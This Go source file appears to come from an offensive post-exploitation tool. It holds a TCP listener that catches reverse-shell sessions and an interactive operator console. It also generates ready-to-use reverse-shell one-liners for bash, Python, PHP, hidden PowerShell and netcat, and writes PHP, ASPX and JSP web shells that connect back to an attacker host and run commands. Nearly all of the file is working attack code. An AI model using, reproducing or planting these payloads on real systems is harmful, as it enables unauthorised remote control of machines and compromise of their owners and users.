package core

import (
	"bufio"
	"fmt"
	"io"
	"net"
	"os"
	"strings"
	"sync"
	"time"
)

type ShellSession struct {
	ID       string
	Target   string
	Protocol string
	Conn     net.Conn
	Reader   *bufio.Reader
	Opened   time.Time
	Closed   bool
	mu       sync.Mutex
}

type ShellListener struct {
	listener net.Listener
	port     int
	Sessions map[string]*ShellSession
	mu       sync.Mutex
	active   bool
}

var GlobalShell *ShellListener

func StartShellListener(port int) (*ShellListener, error) {
	listener, err := net.Listen("tcp", fmt.Sprintf("0.0.0.0:%d", port))
	if err != nil {
		return nil, fmt.Errorf("shell listener: %v", err)
	}

	sl := &ShellListener{
		listener: listener,
		port:     port,
		Sessions: make(map[string]*ShellSession),
		active:   true,
	}

	go sl.acceptLoop()
	GlobalShell = sl

	return sl, nil
}

func (sl *ShellListener) Port() int { return sl.port }

func (sl *ShellListener) acceptLoop() {
	for sl.active {
		conn, err := sl.listener.Accept()
		if err != nil {
			if sl.active {
				time.Sleep(100 * time.Millisecond)
			}
			continue
		}

		session := &ShellSession{
			ID:       fmt.Sprintf("shell_%d", time.Now().UnixNano()),
			Protocol: "tcp",
			Conn:     conn,
			Reader:   bufio.NewReader(conn),
			Opened:   time.Now(),
		}

		sl.mu.Lock()
		sl.Sessions[session.ID] = session
		sl.mu.Unlock()
	}
}

func (sl *ShellListener) Stop() {
	sl.active = false
	sl.listener.Close()
}

func (sl *ShellListener) SessionsCount() int {
	sl.mu.Lock()
	defer sl.mu.Unlock()
	return len(sl.Sessions)
}

func (sl *ShellListener) Interactive() {
	sl.mu.Lock()
	var session *ShellSession
	for _, s := range sl.Sessions {
		session = s
		break
	}
	sl.mu.Unlock()

	if session == nil {
		fmt.Println("[-] No active shell sessions")
		return
	}

	session.Interactive()
}

func ShellPayload(lhost string, lport int, lang string) string {
	switch strings.ToLower(lang) {
	case "bash":
		return fmt.Sprintf("bash -i >& /dev/tcp/%s/%d 0>&1", lhost, lport)
	case "python":
		return fmt.Sprintf("python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"%s\",%d));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"sh\")'", lhost, lport)
	case "python2":
		return fmt.Sprintf("python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"%s\",%d));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"sh\")'", lhost, lport)
	case "php":
		return fmt.Sprintf("php -r '$sock=fsockopen(\"%s\",%d);exec(\"sh <&3 >&3 2>&3\");'", lhost, lport)
	case "powershell":
		return fmt.Sprintf("powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$client = New-Object System.Net.Sockets.TCPClient('%s',%d);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%%{0};while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"", lhost, lport)
	case "nc":
		return fmt.Sprintf("nc -e /bin/sh %s %d", lhost, lport)
	case "nc_simple":
		return fmt.Sprintf("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %s %d >/tmp/f", lhost, lport)
	default:
		return fmt.Sprintf("bash -i >& /dev/tcp/%s/%d 0>&1", lhost, lport)
	}
}

func WriteWebshellPHP(path, lhost string, lport int) string {
	code := fmt.Sprintf(`<?php
$sock=fsockopen("%s",%d);
exec("/bin/sh -i <&3 >&3 2>&3");
?>`, lhost, lport)
	os.WriteFile(path, []byte(code), 0644)
	return path
}

func WriteWebshellASPX(path, lhost string, lport int) string {
	tmpl := `<%%@ Page Language="C#" %%>
<%%@ Import Namespace="System.Net.Sockets" %%>
<%%@ Import Namespace="System.Diagnostics" %%>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {
    using (var client = new TcpClient("%s", %d))
    using (var stream = client.GetStream())
    using (var reader = new System.IO.StreamReader(stream))
    using (var writer = new System.IO.StreamWriter(stream)) {
        writer.WriteLine("connected");
        writer.Flush();
        while (true) {
            var cmd = reader.ReadLine();
            if (cmd == null) break;
            var psi = new ProcessStartInfo("cmd", "/c " + cmd) {
                RedirectStandardOutput = true,
                UseShellExecute = false,
                CreateNoWindow = true
            };
            var proc = Process.Start(psi);
            var output = proc.StandardOutput.ReadToEnd();
            writer.Write(output);
            writer.Flush();
        }
    }
}
</script>`
	code := fmt.Sprintf(tmpl, lhost, lport)
	os.WriteFile(path, []byte(code), 0644)
	return path
}

func WriteWebshellJSP(path, lhost string, lport int) string {
	tmpl := `<%%@ page import="java.io.*,java.net.*" %%>
<%%
Socket s = new Socket("%s", %d);
Process p = Runtime.getRuntime().exec("/bin/sh");
new Thread(() -> {
    try {
        InputStream pi = p.getInputStream();
        OutputStream so = s.getOutputStream();
        byte[] buf = new byte[1024];
        int n;
        while ((n = pi.read(buf)) > 0) so.write(buf, 0, n);
    } catch (Exception e) {}
}).start();
new Thread(() -> {
    try {
        OutputStream po = p.getOutputStream();
        InputStream si = s.getInputStream();
        byte[] buf = new byte[1024];
        int n;
        while ((n = si.read(buf)) > 0) po.write(buf, 0, n);
    } catch (Exception e) {}
}).start();
%%>`
	code := fmt.Sprintf(tmpl, lhost, lport)
	os.WriteFile(path, []byte(code), 0644)
	return path
}

func (s *ShellSession) ReadLine() (string, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.Closed {
		return "", io.EOF
	}
	line, err := s.Reader.ReadString('\n')
	if err != nil {
		s.Closed = true
		s.Conn.Close()
		return "", err
	}
	return strings.TrimRight(line, "\r\n"), nil
}

func (s *ShellSession) Write(data string) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.Closed {
		return io.EOF
	}
	_, err := s.Conn.Write([]byte(data + "\n"))
	if err != nil {
		s.Closed = true
		s.Conn.Close()
	}
	return err
}

func (s *ShellSession) Close() {
	s.mu.Lock()
	defer s.mu.Unlock()
	if !s.Closed {
		s.Closed = true
		s.Conn.Close()
	}
}

func (s *ShellSession) Interactive() {
	defer s.Close()
	reader := bufio.NewReader(os.Stdin)
	fmt.Printf("\n[*] Shell connected to %s\n", s.Target)
	fmt.Println("[*] Type 'exit' to close, 'upload <local> <remote>' to upload")
	fmt.Println()

	for {
		fmt.Print("$ ")
		cmd, _ := reader.ReadString('\n')
		cmd = strings.TrimSpace(cmd)

		if cmd == "exit" || cmd == "quit" {
			break
		}

		s.Write(cmd)
		output, _ := s.ReadLine()
		fmt.Println(output)
	}
}
